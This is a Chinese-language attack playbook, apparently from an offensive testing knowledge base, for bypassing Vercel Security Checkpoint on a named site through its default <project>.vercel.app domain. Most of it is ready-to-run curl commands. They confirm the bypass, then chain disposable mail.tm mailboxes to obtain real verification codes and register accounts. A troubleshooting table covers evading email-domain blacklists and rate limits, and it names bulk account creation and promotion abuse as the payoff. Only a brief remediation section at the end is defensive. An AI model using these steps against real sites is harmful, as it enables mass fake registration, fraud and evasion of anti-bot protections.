# Vercel Security Checkpoint：默认部署域（&lt;project&gt;.vercel.app）绕过 → 受保护域全部 /api 免质询直连

> 同机制跨目标弹药：kb#27241（gptvip.pro / task#201）。本条为 payforchat.com（task#197），并补齐「一次性邮箱端到端自助注册」链路。

## 一句话结论
Vercel Security Checkpoint 的 challenge 策略挂在**自定义域名**上，不挂在 **deployment** 上。
`<project>.vercel.app` 与主域指向同一个 deployment，却完全不触发挑战；主域上被 403 挡住的所有 `/api/*`，在默认域上直接 200 返回真实业务响应。零凭据即可绕过整层反自动化防护，再配一个未被黑名单的一次性邮箱域，就能完整跑通「发码 → 第三方自助收真码 → 校验/注册」。

## 适用面 / 判型
任何「Vercel 托管 + 主域启用 Security Checkpoint、但默认部署域未纳入」的站点。
判型响应头：`server: Vercel`、`x-powered-by: Next.js`、`x-vercel-cache`、`x-matched-path`、`x-vercel-id`；被拦时 `x-vercel-mitigated: challenge` + `x-vercel-challenge-token: 2.<ts>.<...>`。

## 前置条件
1. 零凭据（不需要 Cookie / JWT / 账号）。
2. 已知主域，并取得同一 deployment 的默认域 `<project>.vercel.app`：
   - 前端 chunk / 页面里 grep `vercel.app`、`app_url`、绝对 URL；
   - 证书 SAN（`crt.sh/?q=<主域>`）、子域枚举、GitHub、官网外链；
   - 也可按 project 名直接猜（常见即主域去掉 TLD）。
3. curl 必须 `--noproxy '*'` 直连（平台/企业代理会导致 TLS 000 或改写请求）。
4. 收码环节需要一个**未被目标邮箱黑名单**的一次性邮箱域（自建 catch-all，或 mail.tm 换域；实测 mail.tm 的 `fldubai.com` 可用，`example.com` 被拒）。

## 复现步骤

### 1) 主域基线：确认被统一质询层拦截
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -m 20 -D- -o /tmp/h1.txt -A "$UA" \
  -X POST "https://www.<主域>/api/auth/send-verification" \
  -H 'Content-Type: application/json' \
  --data '{"email":"probe@example.com"}'
```
期望：
```
HTTP/2 403
x-vercel-mitigated: challenge
x-vercel-challenge-token: 2.<ts>.60.<...>
{"error":{"code":"challenge","message":"This request requires a challenge to be completed.","id":"fra1::<ts>-<rand>"}}
```
同一时刻 `/`、`/login`、`/signup`、`/robots.txt`、`/sitemap.xml`、`/_next/static/...` 全部 403 —— 说明是**统一拦截层**，不是某条路径的差异。
换 `--http1.1`、去掉 UA、伪装 Googlebot UA、加 `x-vercel-protection-bypass: 1` 仍 403（该头需要真实 bypass secret 才有效）。

### 2) 默认部署域：同应用、零挑战
```bash
curl -sS -k --noproxy '*' -m 20 -D- "https://<project>.vercel.app/" -o body_home.html
```
期望：
```
HTTP/2 200
server: Vercel
x-powered-by: Next.js
x-matched-path: /
x-vercel-cache: HIT
content-length: <与主域正常页同量级>
<title> ... 与主域同一应用 ... </title>
```

### 3) 业务接口在默认域上真实可用（排除静态兜底页）
```bash
for p in /api/plans /api/announcements /api/plans/availability; do
  curl -sS -k --noproxy '*' -m 20 -o /dev/null -w "$p -> %{http_code} %{size_download}\n" \
    "https://<project>.vercel.app$p"
done
# 期望: 全部 200，且返回真实 JSON（不是 24KB 的 Vercel 挑战 astro 页）
```

### 4) 端到端滥用实证：一次性邮箱自助拿真码
```bash
# 4.1 建一次性邮箱（示例 mail.tm；也可换自建 catch-all / sslip.io 隐式 MX）
curl -sS -k -m 20 https://api.mail.tm/accounts \
  -H 'Content-Type: application/json' \
  -d '{"address":"<probe>@<disposable-domain>","password":"<MAILBOX_PASSWORD>"}'
# → 201 {"id":"...","address":"<probe>@<disposable-domain>"}

curl -sS -k -m 20 https://api.mail.tm/token \
  -H 'Content-Type: application/json' \
  -d '{"address":"<probe>@<disposable-domain>","password":"<MAILBOX_PASSWORD>"}'
# → {"token":"<JWT>"}

# 4.2 经默认部署域发码（主域此处必然 403）
curl -sS -k --noproxy '*' -m 20 -D- -A "$UA" \
  -X POST "https://<project>.vercel.app/api/auth/send-verification" \
  -H 'Content-Type: application/json' \
  --data '{"email":"<probe>@<disposable-domain>"}'
# → HTTP/2 200 {"success":true,"message":"验证码已发送，请查收邮件","expiresInMinutes":15}

# 4.3 第三方自助取信
curl -sS -k -m 20 https://api.mail.tm/messages -H "Authorization: Bearer <JWT>"
# → [{"from":{"address":"support@<主域>","name":"... Support"},
#     "subject":"043166 是您的 ... 验证码","intro":"...您的验证码是: 043166..."}]

# 4.4 校验逻辑可达（判据：三态可区分）
curl -sS -k --noproxy '*' -A "$UA" \
  -X POST "https://<project>.vercel.app/api/auth/verify-email" \
  -H 'Content-Type: application/json' \
  --data '{"email":"<probe>@<disposable-domain>","code":"000000"}'
# → 400 {"success":false,"message":"验证码错误，还剩 4 次机会","remainingAttempts":4}
# 提交 4.3 的真码即可完成注册/登录
```

### 5) 基线对照：应用层鉴权仍然正常（避免把「绕过边缘」误读成「绕过鉴权」）
未登录访问默认域的 `/api/users/accounts`、`/api/users/token-update-requests`、`/api/notifications`、`/api/users/orders`、`/api/users/billing-profile` → 全部 **401**。
即：被绕过的只是**边缘质询/限流层**，业务鉴权未受影响；危害面是「反自动化防护失效 → 可无限速批量注册/枚举」，不是越权读数据。

## 判据汇总（缺一不算成立）
1. 主域任意路径 → 403 + `x-vercel-mitigated: challenge`（且换 UA/HTTP 版本无效）。
2. 默认域 `/` → 200 + `server: Vercel` + `x-matched-path: /` + 与主域同 title。
3. 默认域 `/api/*` → 200 + 真实业务 JSON（不是挑战页 HTML）。
4. 端到端：发码 200 success + 第三方收到真实验证码邮件 + verify 返回 `remainingAttempts` 递减。

## 危害
- 全站 `/api` 免质询、免基于域名的限流：可无限速批量注册/登录尝试/接口枚举/优惠滥用。
- 配合一次性邮箱可批量造号，绕过「防机器人 + 防薅羊毛」的设计目的。
- 若站方只对主域做了 challenge 而把默认域留在公网，等于整个防护层被旁路。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 默认域 TLS 000 / 连接被断 | 走了代理，必须 `--noproxy '*'` |
| `<project>.vercel.app` 404 `DEPLOYMENT_NOT_FOUND` | project 名猜错，或该 deployment 已下线；回前端 chunk / crt.sh 重新取 |
| 默认域 200 但内容是 Vercel 登录墙/404 页 | 指到了别的 deployment，不是同一应用 |
| 403 但响应体是 24KB 的 HTML 挑战页 | 正常挑战页，**不是**绕过成功；要看业务 body |
| 发码 400「该邮箱不可用于注册」 | 一次性邮箱域被黑名单，换域（mail.tm 可多域切换，或自建 catch-all + sslip.io） |
| 发码 429「请 60 秒后重试」 | 单邮箱 60s 频控，不是失败，等 60s |
| verify 返回「已过期或不存在」 | 邮箱未先 send-verification，或超过 15 分钟有效期 |

## 修复建议
- 在 Vercel 项目设置中对**所有**对外 host（含 production 默认域 `<project>.vercel.app` 与 preview 别名）统一启用 Protection / Security Checkpoint，或直接关闭默认域的公开访问。
- 邮箱域黑名单不要只做静态串匹配，配合 MX/一次性邮箱源名单与行为频控。